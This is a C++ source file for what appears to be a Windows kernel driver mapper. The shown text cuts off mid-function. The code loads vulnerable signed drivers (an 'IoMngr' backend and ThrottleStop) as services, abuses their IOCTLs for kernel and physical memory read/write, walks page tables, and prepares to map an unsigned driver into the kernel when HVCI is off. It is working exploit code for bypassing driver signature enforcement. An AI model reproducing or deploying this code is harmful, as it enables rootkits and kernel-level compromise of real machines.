#include "ExecSession.h"

#include "EnvironmentProbe.h"
#include "ExecPrime.h"
#include "ExportResolver.h"
#include "IatPatch.h"
#include "ThrottleStopBackend.h"
#include "ImageValidator.h"
#include "ImportAudit.h"
#include "IoMngrBackend.h"
#include "MapperEngine.h"
#include "Relocator.h"
#include "ServiceUtils.h"
#include "StagingData.h"
#include "StagingPages.h"

#include <algorithm>
#include <cstring>
#include <fstream>
#include <iterator>

#ifndef WIN32_LEAN_AND_MEAN
#define WIN32_LEAN_AND_MEAN
#endif
#include <windows.h>

namespace dl
{
    namespace
    {
        inline std::string Lower(std::string s)
        {
            for (char& c : s)
                c = static_cast<char>(::tolower(static_cast<unsigned char>(c)));
            return s;
        }

        inline std::string LeafOf(const std::string& path)
        {
            const size_t p = path.find_last_of('\\');
            return p == std::string::npos ? path : path.substr(p + 1);
        }

        bool ReadAllBytesNarrow(const std::string& path,
                                std::vector<uint8_t>& out)
        {
            std::ifstream f(path.c_str(), std::ios::binary);
            if (!f)
                return false;
            out.assign(std::istreambuf_iterator<char>(f),
                       std::istreambuf_iterator<char>());
            return true;
        }

        bool ReadAllBytesWide(const std::wstring& path,
                              std::vector<uint8_t>& out)
        {
            std::ifstream f(path.c_str(), std::ios::binary);
            if (!f)
                return false;
            out.assign(std::istreambuf_iterator<char>(f),
                       std::istreambuf_iterator<char>());
            return true;
        }

        // ---- op6 mode-5 kernel-VA reader (wire VM-proven, IoMngrBackend rung)
        class KernelReader
        {
        public:
            KernelReader() = default;
            bool Init(IoMngrBackend& backend, size_t attempts, std::string& diag)
            {
                _backend = &backend;
                if (!StagingPages::Acquire(1, attempts, kMaxStagingPfn,
                                           _page, diag) ||
                    !_page.MapViews(diag))
                {
                    std::string rel;
                    _page.FullRelease(rel);
                    return false;
                }
                const uint8_t* m =
                    reinterpret_cast<const uint8_t*>(0x7FFE0000ull);
                for (uint32_t o = 0; o + 0x70 <= 0x1000; o += 8)
                {
                    bool zero = true;
                    for (uint32_t k = 0; k < 0x70; ++k)
                        if (m[o + k])
                        {
                            zero = false;
                            break;
                        }
                    if (zero)
                    {
                        _hdrOff = o;
                        _ok = true;
                        return true;
                    }
                }
                std::string rel;
                _page.FullRelease(rel);
                diag = "no zero KUSD header window";
                return false;
            }

            ~KernelReader() { Release(); }
            KernelReader(const KernelReader&) = delete;
            KernelReader& operator=(const KernelReader&) = delete;

            bool Read(uint64_t va, uint8_t* out, uint32_t count)
            {
                if (!_ok || count == 0 || count > 0x1000)
                    return false;
                // TS-window mode: the fixed low-PA window + u64
                // readback - _page is EMPTY in this mode and must not
                // be touched (Pages()[0].view on an empty vector is
                // the 0x6F801 crash)
                if (_winPa)
                {
                    OpData op{};
                    op.op = 6;
                    op.mode = 5;
                    op.u.batchHdr = 0xFFFFF78000000000ull + _hdrOff;
                    op.srcVa = va;
                    op.dstPa = _winPa;
                    op.count = count;
                    std::vector<uint8_t> wire(sizeof(OpData), 0);
                    memcpy(wire.data(), &op, sizeof(OpData));
                    auto res = _backend->RawIoctl(
                        0x22E018u, wire, uint32_t(sizeof(OpData)));
                    if (res.status != 0 ||
                        res.out.size() != sizeof(OpData))
                        return false;
                    return _ts->PhysRead(_winPa, out, count);
                }
                uint8_t* view = _page.Pages()[0].view;
                // flush only the window we actually use: the surveys and
                // gates issue thousands of small reads and each full-page
                // memset+flush was pure per-call overhead
                memset(view, 0, count);
                StagingPages::FlushViewStore(view, count);

                OpData op{};
                op.op = 6;
                op.mode = 5;
                op.u.batchHdr = 0xFFFFF78000000000ull + _hdrOff;
                op.srcVa = va;
                op.dstPa = uint32_t(_page.Pages()[0].Pa());
                op.count = count;
                std::vector<uint8_t> wire(sizeof(OpData), 0);
                memcpy(wire.data(), &op, sizeof(OpData));
                auto res = _backend->RawIoctl(0x22E018u, wire,
                                              uint32_t(sizeof(OpData)));
                if (res.status != 0 || res.out.size() != sizeof(OpData))
                    return false;
                StagingPages::FlushViewStore(view, count);
                memcpy(out, view, count);
                return true;
            }

            // TS-window init: same KUSD hdr scan (user-mode), but the
            // op6 window is a FIXED low PA read back through the u64
            // physical leg - no AWE <4GB draw, so the dry-pool class
            // cannot block a session. The caller owns the window bytes
            // (save/restore).
            bool InitTS(IoMngrBackend& backend, ThrottleStopBackend& ts,
                        uint32_t windowPa, std::string& diag)
            {
                _backend = &backend;
                _ts = &ts;
                _winPa = windowPa;
                const uint8_t* m =
                    reinterpret_cast<const uint8_t*>(0x7FFE0000ull);
                for (uint32_t o = 0; o + 0x70 <= 0x1000; o += 8)
                {
                    bool zero = true;
                    for (uint32_t k = 0; k < 0x70; ++k)
                        if (m[o + k])
                        {
                            zero = false;
                            break;
                        }
                    if (zero)
                    {
                        _hdrOff = o;
                        _ok = true;
                        return true;
                    }
                }
                diag = "no zero KUSD header window";
                return false;
            }

            void Release()
            {
                if (_ok && !_winPa)
                {
                    std::string rel;
                    _page.FullRelease(rel);
                }
                _ok = false;
            }

        private:
            IoMngrBackend* _backend = nullptr;
            StagingPages _page;
            uint32_t _hdrOff = 0;
            ThrottleStopBackend* _ts = nullptr;
            uint32_t _winPa = 0;
            bool _ok = false;
        };

        // Same walk without the <4GB ceiling: the TS write leg makes any
        // PFN usable (rows above the u32 wire route to PhysWrite).
        bool PfnOfAny(KernelReader& r, uint64_t pteBase, uint64_t va,
                      uint32_t& pfnOut, std::string& diag)
        {
            const uint64_t pteVa =
                pteBase + ((va >> 12) & 0xFFFFFFFFFull) * 8;
            uint64_t pte = 0;
            if (!r.Read(pteVa, reinterpret_cast<uint8_t*>(&pte), 8))
            {
                char line[128];
                snprintf(line, sizeof(line),
                         "pte read failed for VA 0x%llX (pteVa 0x%llX)",
                         (unsigned long long)va,
                         (unsigned long long)pteVa);
                diag = line;
                return false;
            }
            if ((pte & 1ull) == 0)
            {
                char line[192];
                snprintf(line, sizeof(line),
                         "pte not present for VA 0x%llX (pteVa 0x%llX, "
                         "pte 0x%016llX)",
                         (unsigned long long)va,
                         (unsigned long long)pteVa,
                         (unsigned long long)pte);
                diag = line;
                return false;
            }
            if (pte & (1ull << 7))
            {
                char line[128];
                snprintf(line, sizeof(line),
                         "pte is large-page for VA 0x%llX (pteVa 0x%llX)",
                         (unsigned long long)va,
                         (unsigned long long)pteVa);
                diag = line;
                return false;
            }
            pfnOut = uint32_t((pte >> 12) & 0x000FFFFFFFFFFull);
            return true;
        }

        bool ReadU64(KernelReader& r, uint64_t va, uint64_t& out)
        {
            return r.Read(va, reinterpret_cast<uint8_t*>(&out), 8);
        }

        // PTE self-map walk: PFN from the page's PTE (present, not large,
        // under the <4GB u32 wire ceiling). The index is the LOW 36 BITS of
        // va>>12 - the canonical upper bits are NOT part of the index (a
        // no-mask formula adds 0xFFFFF<<3 and crosses out of the self-map -
        // fire #9's crash; a 24-bit mask truncates instead - the original
        // bug). Correct: pteVa = pteBase + ((va>>12) & 0xF_FFFF_FFFF) * 8.
        // Every failure diag carries VA + pteVa (+ the raw PTE where read)
        // so a client-side failure identifies the broken link in-band.
        // diag "pfn ... <4GB wire" is RETRYABLE (reload = new placement);
        // "pte not present"/"pte read failed" are treated as transient by
        // the placement loop (lane-corruption class; see the walk site);
        // large-page is terminal.
        bool PfnOf(KernelReader& r, uint64_t pteBase, uint64_t va,
                   uint32_t& pfnOut, std::string& diag)
        {
            pfnOut = 0;   // out param: never leave a stale draw behind
            const uint64_t pteVa =
                pteBase + ((va >> 12) & 0xFFFFFFFFFull) * 8;
            uint64_t pte = 0;
            if (!r.Read(pteVa, reinterpret_cast<uint8_t*>(&pte), 8))
            {
                char line[128];
                snprintf(line, sizeof(line),
                         "pte read failed for VA 0x%llX (pteVa 0x%llX)",
                         (unsigned long long)va,
                         (unsigned long long)pteVa);
                diag = line;
                return false;
            }
            if ((pte & 1ull) == 0)
            {
                char line[192];
                snprintf(line, sizeof(line),
                         "pte not present for VA 0x%llX (pteVa 0x%llX, "
                         "pte 0x%016llX)",
                         (unsigned long long)va,
                         (unsigned long long)pteVa,
                         (unsigned long long)pte);
                diag = line;
                return false;
            }
            if (pte & (1ull << 7))
            {
                char line[128];
                snprintf(line, sizeof(line),
                         "pte is large-page for VA 0x%llX (pteVa 0x%llX)",
                         (unsigned long long)va,
                         (unsigned long long)pteVa);
                diag = line;
                return false;
            }
            const uint64_t pfn = (pte >> 12) & 0x000FFFFFFFFFFull;
            if (pfn == 0 || pfn > kMaxStagingPfn)
            {
                // report the refused draw: the placement loop reads it
                // to detect the sequential free-list walker (the +0x12
                // PFN-per-reload signature - retries march AWAY from 4GB)
                pfnOut = uint32_t(pfn);
                char line[96];
                snprintf(line, sizeof(line),
                         "pfn 0x%llX outside the <4GB wire (VA 0x%llX)",
                         pfn, (unsigned long long)va);
                diag = line;
                return false;
            }
            pfnOut = uint32_t(pfn);
            return true;
        }

        bool ReadU64Nc(KernelReader& r, uint64_t va, uint64_t& out)
        {
            return ReadU64(r, va, out);
        }

        bool ReadAllBytesNarrow2(const std::string& path,
                                 std::vector<uint8_t>& out)
        {
            return ReadAllBytesNarrow(path, out);
        }
    } // namespace

    ExecSessionResult RunExecSession(const ExecSessionConfig& cfg)
    {
        ExecSessionResult res;
        auto log = [&](const char* line)
        {
            if (cfg.log)
                cfg.log(line, cfg.logCtx);
        };
        auto fail = [&](const std::string& e)
        {
            res.error = e;
            return res;
        };

        // every session log names its build: a failure log must be
        // attributable to an exe (a pre-residency exe's log was misread
        // as current-code behavior - the 0xA134C placement anomaly)
        {
            char line[72];
            snprintf(line, sizeof(line),
                     "exec-session build " __DATE__ " " __TIME__);
            log(line);
        }

        if (cfg.subjectImage.empty())
            return fail("subject image empty");
        if (cfg.backendSysPath.empty() && cfg.backendImage.empty())
            return fail("no backend source (path or embedded bytes)");
        if (cfg.mmPteBaseRva == 0 || cfg.ntBuildNumberRva == 0 ||
            cfg.winBuild == 0)
            return fail("no PTE-base source (mmPteBaseRva + ntBuildNumberRva"
                        " + winBuild)");

        // backend file bytes: ledger + stage-1 pattern gate
        std::vector<uint8_t> ioBytes;
        std::string tempBackendPath;   // set when we dropped embedded bytes
        std::string backendSysPath = cfg.backendSysPath;
        if (!backendSysPath.empty())
        {
            if (!ReadAllBytesNarrow(backendSysPath, ioBytes))
                return fail("cannot read the backend file");
        }
        else if (!cfg.backendImage.empty())
        {
            // drop the embedded backend to a temp .sys; SCM staging needs
            // a real file. Deleted on teardown.
            char tempDir[MAX_PATH] = {};
            if (!GetTempPathA(MAX_PATH, tempDir))
                return fail("cannot resolve the temp directory");
            char tempFile[MAX_PATH] = {};
            GetTempFileNameA(tempDir, "iom", 0, tempFile);
            std::string sysPath(tempFile);
            sysPath += ".sys";
            MoveFileA(tempFile, sysPath.c_str()); // GetTempFileName made an empty file; claim the .sys name
            std::ofstream out(sysPath.c_str(), std::ios::binary | std::ios::trunc);
            if (!out)
                return fail("cannot write the embedded backend to temp");
            out.write(reinterpret_cast<const char*>(cfg.backendImage.data()),
                      static_cast<std::streamsize>(cfg.backendImage.size()));
            out.close();
            tempBackendPath = sysPath;
            backendSysPath = sysPath;
            if (!ReadAllBytesNarrow(backendSysPath, ioBytes))
                return fail("cannot read the dropped backend file");
        }
        else
            return fail("no backend source (path or embedded bytes)");

        // ---- HVCI gate ---------------------------------------------------
        {
            EnvironmentProbe env;
            IntegrityState ci;
            if (env.QueryIntegrity(ci) && (ci.hvciKmci || ci.hvciStrict))
                return fail("HVCI enforced - image patching refused");
        }

        // ---- ledger (pattern gate inside PlanStage1; ledger here) ---------
        CaveLedger ledger;
        {
            std::string diag;
            if (!ExecPrime::LoadLedger(ioBytes, ledger, diag))
                return fail("ledger refused: " + diag);
        }

        // ---- subject: validate + plan shape --------------------------------
        const ImageReport pre = ImageValidator::ValidateBytes(
            cfg.subjectImage.data(), cfg.subjectImage.size());
        if (pre.HasFail())
            return fail("subject stage-1 validation refused");

        // ---- io leg: bring-up/cycle pair (placement retries reload it) -----
        EnvironmentProbe env;
        std::string ioService, ioDevice, ioStagedPath;
        bool ioBroughtUp = false;
        IoMngrBackend backend;

        auto parkedName = [&]() -> std::string
        {
            wchar_t exePath[MAX_PATH] = {};
            if (!GetModuleFileNameW(nullptr, exePath, MAX_PATH))
                return {};
            std::wstring svcFile(exePath);
            const size_t slash = svcFile.find_last_of(L'\\');
            if (slash == std::wstring::npos)
                return {};
            svcFile = svcFile.substr(0, slash + 1) + L"execprime.svc";
            std::ifstream in(svcFile.c_str());
            std::string name;
            if (in.is_open() && (in >> name))
                return name;
            return {};
        };

        // Stage a fresh service instance and OWN it. NEVER accept a
        // probe-open device: the device name is the fixed WTDMIoMngr, so a
        // prior session's corpse in its unload window (device opens, op6
        // answers zeros) is indistinguishable from a healthy instance.
        // Park-name hygiene, a bounded device-gone wait, then a fresh
        // stage; the caller opens its own backend handle afterwards.
        auto stageFresh = [&](std::string& diag) -> bool
        {
            {
                IoMngrBackend probe;
                const bool up = probe.Open();
                probe.Close();
                if (up)
                {
                    const std::string parked = parkedName();
                    if (!parked.empty())
                    {
                        ServiceUtils::Stop(parked);
                        ServiceUtils::Delete(parked);
                    }
                    log("previous instance present - waiting it out");
                    for (int i = 0; i < 48; ++i)
                    {
                        IoMngrBackend probe2;
                        const bool still = probe2.Open();
                        probe2.Close();
                        if (!still)
                            break;
                        Sleep(250);
                    }
                    IoMngrBackend probe3;
                    const bool alive = probe3.Open();
                    probe3.Close();
                    if (alive)
                    {
                        diag = "WTDMIoMngr device held by an instance "
                               "that will not unload - retry in a few "
                               "seconds or reboot";
                        return false;
                    }
                }
            }
            ioService = ServiceUtils::RandomName();
            ioDevice.clear();
            ioStagedPath.clear();
            if (!ServiceUtils::BringUp(backendSysPath, ioService, ioDevice,
                                       ioStagedPath))
            {
                diag = "service bring-up failed";
                return false;
            }
            ioBroughtUp = true;
            // park the name: later cycles (and later runs) can stop a load
            // whose BringUp name nobody recorded otherwise, and the ioBase
            // query matches it in the module table
            wchar_t exePath[MAX_PATH] = {};
            if (GetModuleFileNameW(nullptr, exePath, MAX_PATH))
            {
                std::wstring svcFile(exePath);
                const size_t slash = svcFile.find_last_of(L'\\');
                if (slash != std::wstring::npos)
                {
                    svcFile = svcFile.substr(0, slash + 1) + L"execprime.svc";
                    std::ofstream out(svcFile.c_str(), std::ios::trunc);
                    out << ioService;
                }
            }
            IoMngrBackend verify;
            const bool up = verify.Open();
            verify.Close();
            if (!up)
            {
                diag = "staged service has no device";
                return false;
            }
            return true;
        };
        const uint32_t kTsReaderWindowPa = 0x110000u;

        // ---- optional ThrottleStop write leg (u64 phys R/W; see
        // ExecSession.h). Staged as its own service; the device name is
        // the service name (decoded ABI: \\.\{ServiceName}).
        ThrottleStopBackend tsBackend;
        std::string tsService, tsDevice, tsStagedPath;
        bool tsBroughtUp = false;
        auto tsLegUp = [&](std::string& diag2) -> bool
        {
            // FIXED service name: the TS driver's unload path double-frees
            // (0x19_0x22, dump 103026-6562), so finalTeardown leaves it
            // resident. A fixed name lets the next session REUSE the
            // resident instance instead of stacking a new one.
            static const char* const kTsServiceName = "dl_ts_leg";
            tsService = kTsServiceName;
            if (!ServiceUtils::BringUp(cfg.tsBackendSysPath, tsService,
                                       tsDevice, tsStagedPath))
            {
                // A resident instance from a previous session may still be
                // settling: retry once, then try opening the device anyway
                // (BringUp can fail on an existing service while the
                // device is perfectly usable).
                ServiceUtils::Start(tsService);
            }
            tsBroughtUp = true;
            if (!tsBackend.Open(tsService))
            {
                diag2 = "ThrottleStop device open failed";
                return false;
            }
            return true;
        };
        const bool tsWriteLeg = !cfg.tsBackendSysPath.empty();
        if (tsWriteLeg)
        {
            std::string tsDiag;
            if (!tsLegUp(tsDiag))
                return fail(tsDiag);
            char line[96];
            snprintf(line, sizeof(line),
                     "ts write leg up (service %s, u64 rows)",
                     tsService.c_str());
            log(line);
        }
        // TS reader-window bytes: saved before the session, restored by
        // finalTeardown (the save/restore protocol proven over this
        // region all session)
        uint8_t tsWinSaved[16];
        if (tsWriteLeg)
            tsBackend.PhysRead(kTsReaderWindowPa, tsWinSaved, 16);
        auto legDown = [&]()
        {
            backend.Close();
            tsBackend.Close();
            // TS stays resident here too (unload double-free, see
            // finalTeardown) - only the ioManager leg is torn down.
            tsService.clear();
            tsStagedPath.clear();
            if (!ioService.empty())
                ServiceUtils::TearDown(ioService, ioStagedPath, true);
            ioService.clear();
            ioStagedPath.clear();
        };
        auto finalTeardown = [&]()
        {
            backend.Close();
            if (tsWriteLeg)
                tsBackend.PhysWrite(kTsReaderWindowPa, tsWinSaved, 16);
            tsBackend.Close();
            // TS service is NOT torn down: its unload path double-frees a
            // contiguous transfer buffer after error-path frees (0x19_0x22
            // in MmFreeContiguousMemory, dump 103026-6562 - only our TS
            // module still loaded, ioManager already stopped, crash during
            // service teardown from ClientMode). Left resident it is inert,
            // and the next session reuses it through the existing
            // "device already loaded" path.
            if (tsBroughtUp && !tsService.empty())
                log("ts service left resident (unload double-free banked, "
                    "103026-6562)");
            if (ioBroughtUp && !ioService.empty() &&
                !ServiceUtils::TearDown(ioService, ioStagedPath, true))
                res.serviceTornDown = false;
            if (!tempBackendPath.empty())
                DeleteFileA(tempBackendPath.c_str());
        };

        std::string legDiag;
        if (!stageFresh(legDiag))
            return fail("ioManager leg unavailable: " + legDiag);
        if (!backend.Open())
            return fail("ioManager device open failed after bring-up");

        // ---- module enum (nt boot-stable; io re-walked per placement) ------
        uint64_t ntBase = 0;
        {
            std::vector<ModuleInfo> m1, m2;
            env.QueryModules(m1);
            env.QueryDriverBases(m2, nullptr);
            for (const auto* list : {&m1, &m2})
                for (const auto& m : *list)
                    if (m.base != 0 && Lower(LeafOf(m.path)) == "ntoskrnl.exe")
                    {
                        ntBase = m.base;
                        break;
                    }
            if (!ntBase)
            {
                finalTeardown();
                return fail("module enum failed for ntoskrnl");
            }
        }

        // ---- import catalog (boot-stable bases) ------------------------------
        IatCatalog catalog;
        {
            const ImportAuditResult ia = ImportAudit::Run(
                cfg.subjectImage.data(), cfg.subjectImage.size());
            if (!ia.ok)
            {
                finalTeardown();
                return fail("subject import audit failed");
            }
            std::vector<std::string> dlls;
            for (const auto& item : ia.items)
                if (std::find(dlls.begin(), dlls.end(), item.dll) == dlls.end())
                    dlls.push_back(item.dll);
            for (const std::string& dll : dlls)
            {
                const std::string dllLower = Lower(dll);
                uint64_t base = 0;
                {
                    std::vector<ModuleInfo> m1, m2;
                    env.QueryModules(m1);
                    env.QueryDriverBases(m2, nullptr);
                    for (const auto* list : {&m1, &m2})
                        for (const auto& m : *list)
                            if (m.base != 0 &&
                                Lower(LeafOf(m.path)) == dllLower)
                            {
                                base = m.base;
                                break;
                            }
                }
                const bool shim = base == 0;
                const uint64_t useBase = shim ? ntBase : base;
                std::vector<uint8_t> imgBytes;
                std::wstring p1 = L"C:\\Windows\\System32\\";
                std::wstring p2 = L"C:\\Windows\\System32\\drivers\\";
                for (char c : dll)
                {
                    p1.push_back(static_cast<wchar_t>(c));
                    p2.push_back(static_cast<wchar_t>(c));
                }
                if (!ReadAllBytesWide(p1, imgBytes) &&
                    !ReadAllBytesWide(p2, imgBytes))
                {
                    finalTeardown();
                    return fail("importee image missing: " + dll);
                }
                ExportTable table =
                    ExportResolver::Load(imgBytes.data(), imgBytes.size());
                if (!table.ok)
                {
                    finalTeardown();
                    return fail("export table failed: " + dll);
                }
                if (shim)
                {
                    for (const auto& item : ia.items)
                    {
                        if (item.dll != dll || item.byOrdinal)
                            continue;
                        const ResolveOutcome ro = ExportResolver::Resolve(
                            table, item.function.c_str());
                        if (!ro.ok && !ro.forwarded)
                        {
                            finalTeardown();
                            return fail(dll + " not loaded and ntoskrnl "
                                         "lacks " + item.function);
                        }
                    }
                }
                std::string err;
                if (!catalog.Add({dll, useBase, std::move(table)}, err))
                {
                    finalTeardown();
                    return fail("catalog add: " + err);
                }
            }
        }

        // ---- staging + plan ---------------------------------------------------
        const size_t pagesNeeded = size_t((pre.sizeOfImage + 0xFFF) / 0x1000) + 1;
        StagingPages staging;
        std::string diag;
        if (!StagingPages::Acquire(pagesNeeded, cfg.acquireAttempts,
                                   kUnboundedPfn, staging, diag) ||
            !staging.MapViews(diag))
        {
            std::string rel;
            staging.FullRelease(rel);
            finalTeardown();
            return fail("staging acquire failed: " + diag);
        }

        const std::wstring driverNameW =
            cfg.driverNameW.empty() ? L"\\Driver\\DevoDriver" : cfg.driverNameW;
        const std::wstring registryPathW =
            cfg.registryPathW.empty()
                ? L"\\Registry\\Machine\\System\\CurrentControlSet\\Services\\"
                  L"DevoDriver"
                : cfg.registryPathW;

        MapRequest req;
        req.peImage = cfg.subjectImage;
        req.residency = cfg.freeAfterEntry ? Residency::FreeAfterEntry
                                          : Residency::KeepResident;
        req.importAnchors = &catalog;
        req.staging = &staging;
        req.emitWirePlans = false; // exec-prime: stage rows never fire
        req.driverNameW = driverNameW;
        req.registryPathW = registryPathW;
        MapperEngine engine;
        MapPlan plan;
        if (engine.PlanMap(req, plan) != 0)
        {
            std::string rel;
            staging.FullRelease(rel);
            finalTeardown();
            return fail("PlanMap refused the subject");
        }
        StagingContent content;
        req.committedOut = &content;

        // re-plan to fill committedOut (PlanMap mutates its internal copy;
        // a second identical run is deterministic and hands us the bytes)
        if (engine.PlanMap(req, plan) != 0)
        {
            std::string rel;
            staging.FullRelease(rel);
            finalTeardown();
            return fail("PlanMap (committed pass) refused the subject");
        }

        StagingPages scratch;
        if (!StagingPages::Acquire(1, cfg.acquireAttempts, kUnboundedPfn,
                                   scratch, diag) ||
            !scratch.MapViews(diag))
        {
            std::string rel;
            staging.FullRelease(rel);
            scratch.FullRelease(rel);
            finalTeardown();
            return fail("scratch acquire failed: " + diag);
        }
        uint8_t* scratchView = scratch.Pages()[0].view;
        memset(scratchView, 0, kStagingPage);
        for (size_t i = 0; i < staging.Count(); ++i)
        {
            const uint64_t pa = staging.Pages()[i].Pa();
            memcpy(scratchView + 0x10 + i * 8, &pa, 8);
        }
        StagingPages::FlushViewStore(scratchView, kStagingPage);

        // ---- PLACEMENT-RETRY LOOP --------------------------------------------
        // On >4GB machines the kernel can place ioManager's patch pages
        // above the u32 PA wire (fire #13: PFN 0x81AA02). Cycling the
        // backend service re-rolls the placement (fresh draw per load) -
        // no allocations, no pressure tricks, just reloads. Every attempt
        // re-enumerates ioBase and re-walks the PFNs; the PTE-base gates
        // are verified on the first attempt (they are reload-independent).
        uint32_t stubPfn = 0, cavePfn = 0;
        bool prevWire = false;
        uint32_t prevWirePfn = 0;
        uint64_t ioBase = 0;
        uint64_t stubVa = 0;
        uint32_t hostRvaPick = 0;
        uint64_t mapFn = 0, unmapFn = 0, specifyFn = 0, freeFn = 0,
                 getPhysFn = 0;
        bool placementOk = false;
        std::string placementErr;
        uint64_t pteBase = cfg.pteBaseOverride;

        for (uint32_t attempt = 1;
             attempt <= cfg.placementAttempts && !placementOk;
             ++attempt)
        {
            if (attempt > 1)
            {
                char line[64];
                snprintf(line, sizeof(line),
                         "placement attempt %u (service reload)", attempt);
                log(line);
                backend.Close();
                if (!ioService.empty())
                    ServiceUtils::TearDown(ioService, ioStagedPath, true);
                ioService.clear();
                ioStagedPath.clear();
                std::string d;
                if (!stageFresh(d))
                {
                    placementErr = "service reload failed: " + d;
                    break;
                }
                if (!backend.Open())
                {
                    placementErr = "backend open failed after reload";
                    break;
                }
            }

            KernelReader reader;
            if (!reader.Init(backend, cfg.acquireAttempts, diag))
            {
                // dry <4GB pool: fall back to the TS window (fixed low
                // PA + u64 readback) when the write leg is present
                if (!tsWriteLeg ||
                    !reader.InitTS(backend, tsBackend,
                                   kTsReaderWindowPa, diag))
                {
                    placementErr = "reader init: " + diag;
                    break;
                }
            }

            // LIVENESS GATE (fire #14, main PC): a backend instance that
            // survived a crashed session answers op6 reads with ZEROED
            // buffers - device up, ioctls complete, content dead. The first
            // read must decode to the offsets' build; on mismatch, cycle
            // the service once (fresh instance = working lane) and retry.
            bool laneLive = false;
            for (int laneTry = 0; laneTry < 2 && !laneLive; ++laneTry)
            {
                if (laneTry == 1)
                {
                    reader.Release();
                    log("live read dead - cycling the backend service");
                    backend.Close();
                    if (!ioService.empty())
                        ServiceUtils::TearDown(ioService, ioStagedPath, true);
                    ioService.clear();
                    ioStagedPath.clear();
                    std::string d;
                    // set placementErr before breaking: a silent break
                    // here would report the PREVIOUS attempt's error
                    if (!stageFresh(d))
                    {
                        placementErr = "service reload failed: " + d;
                        break;
                    }
                    if (!backend.Open())
                    {
                        placementErr = "backend open failed after cycle";
                        break;
                    }
                    if (!reader.Init(backend, cfg.acquireAttempts,
                                     diag) &&
                        (!tsWriteLeg ||
                         !reader.InitTS(backend, tsBackend,
                                        kTsReaderWindowPa, diag)))
                    {
                        placementErr = "reader re-init after cycle: " +
                                       diag;
                        break;
                    }
                }
                uint64_t rawBuild = 0;
                laneLive = ReadU64(reader, ntBase + cfg.ntBuildNumberRva,
                                   rawBuild) &&
                    uint32_t(rawBuild & 0x0FFFFFFFull) == cfg.winBuild;
            }
            if (!laneLive)
            {
                reader.Release();
                placementErr =
                    "op6 lane dead (reads return zeros) - the backend "
                    "service survived a crashed session; cycled once and "
                    "still dead. Load again (fresh boot preferred).";
                break;
            }
            log("op6 lane live (build decoded)");

            // ioBase AFTER the lane gate: a lane cycle re-loads the
            // ioManager service and the fresh image lands at a NEW base -
            // a pre-cycle ioBase points at the torn-down image and every
            // walk of it reads a zero PTE (the 0x...0C134C incident)
            {
                std::vector<ModuleInfo> m1, m2;
                env.QueryModules(m1);
                env.QueryDriverBases(m2, nullptr);
                auto match = [&](const std::string& leaf) -> uint64_t
                {
                    for (const auto* list : {&m1, &m2})
                        for (const auto& m : *list)
                            if (m.base != 0 &&
                                Lower(LeafOf(m.path)) == leaf)
                                return m.base;
                    return 0;
                };
                std::string stagedLeaf;
                if (!ioStagedPath.empty())
                    stagedLeaf = Lower(LeafOf(ioStagedPath));
                ioBase = 0;
                if (!stagedLeaf.empty())
                    ioBase = match(stagedLeaf);
                if (!ioBase)
                    ioBase = match("iomanager.sys");
                if (!ioBase)
                {
                    // parked name (from this or an earlier run)
                    wchar_t exePath[MAX_PATH] = {};
                    if (GetModuleFileNameW(nullptr, exePath, MAX_PATH))
                    {
                        std::wstring svcFile(exePath);
                        const size_t slash = svcFile.find_last_of(L'\\');
                        if (slash != std::wstring::npos)
                            svcFile = svcFile.substr(0, slash + 1) +
                                      L"execprime.svc";
                        std::ifstream in(svcFile.c_str());
                        std::string last;
                        if (in.is_open() && (in >> last) && !last.empty())
                            ioBase = match(Lower(last + ".sys"));
                    }
                }
                if (!ioBase)
                {
                    // unique SizeOfImage match (orphaned loads)
                    IMAGE_DOS_HEADER dos{};
                    IMAGE_NT_HEADERS64 nth{};
                    if (ioBytes.size() > sizeof(dos) + sizeof(nth))
                    {
                        memcpy(&dos, ioBytes.data(), sizeof(dos));
                        if (dos.e_magic == IMAGE_DOS_SIGNATURE &&
                            dos.e_lfanew > 0 &&
                            size_t(dos.e_lfanew) + sizeof(nth) <=
                                ioBytes.size())
                        {
                            memcpy(&nth, ioBytes.data() + dos.e_lfanew,
                                   sizeof(nth));
                            if (nth.Signature == IMAGE_NT_SIGNATURE)
                            {
                                const ModuleInfo* hit = nullptr;
                                size_t hits = 0;
                                for (const auto& m : m1)
                                    if (m.size ==
                                        nth.OptionalHeader.SizeOfImage)
                                    {
                                        hit = &m;
                                        ++hits;
                                    }
                                if (hits == 1 && hit)
                                    ioBase = hit->base;
                            }
                        }
                    }
                }
                if (!ioBase)
                {
                    placementErr = "ioManager not found in the module table";
                    break;
                }
                if ((ioBase & 0xFFFF800000000000ull) !=
                    0xFFFF800000000000ull)
                {
                    char line[128];
                    snprintf(line, sizeof(line),
                             "ioManager base implausible: 0x%llX",
                             (unsigned long long)ioBase);
                    placementErr = line;
                    break;
                }
            }
            stubVa = ioBase + kWindowStubRva;

            uint64_t pteBase = cfg.pteBaseOverride;
            if (!pteBase)
            {
                // MmPteBase via op6 — the PTEWALK-VALIDATED path on both
                // machines (main PC: 0xFFFFF900…, walks + readbacks green;
                // VM: 0xFFFF8300…, walks green). The CR3-derivation detour
                // (PsInit→DirBase→PML4) is retired: on the main PC it read
                // a zeros-page at EPROCESS+0x28 and found no self-ref
                // (fire #13-class); the MmPteBase global never misread.
                if (!ReadU64(reader, ntBase + cfg.mmPteBaseRva, pteBase))
                {
                    reader.Release();
                    placementErr = "MmPteBase read failed";
                    break;
                }
            }
            if (!pteBase ||
                (pteBase & 0xFFFF800000000000ull) != 0xFFFF800000000000ull)
            {
                reader.Release();
                placementErr = "PTE base implausible";
                break;
            }
            // gates: verified on the FIRST attempt only (reload-independent);
            // a reload cannot fix a wrong offsets file
            if (attempt == 1)
            {
                uint64_t raw = 0;
                if (!ReadU64(reader, ntBase + cfg.ntBuildNumberRva, raw))
                {
                    reader.Release();
                    placementErr = "NtBuildNumber read failed";
                    break;
                }
                const uint32_t liveBuild = uint32_t(raw & 0x0FFFFFFFull);
                if (liveBuild != cfg.winBuild)
                {
                    reader.Release();
                    char line[160];
                    snprintf(line, sizeof(line),
                             "running kernel build %u != offsets build %u - "
                             "regenerate the offsets on this machine",
                             liveBuild, cfg.winBuild);
                    placementErr = line;
                    break;
                }
                log("kernel build matches");

                uint64_t usdPte = 0;
                if (!reader.Read(
                        pteBase + (((0xFFFFF78000000000ull >> 12) &
                                    0xFFFFFFFFFull) *
                                   8),
                        reinterpret_cast<uint8_t*>(&usdPte), 8) ||
                    (usdPte & 1ull) == 0 || (usdPte & (1ull << 7)) != 0)
                {
                    reader.Release();
                    placementErr =
                        "PTE base failed the KUSD sanity walk - regenerate "
                        "offsets ON THIS MACHINE";
                    break;
                }
            }
            if (attempt == 1)
            {
                char line[176];
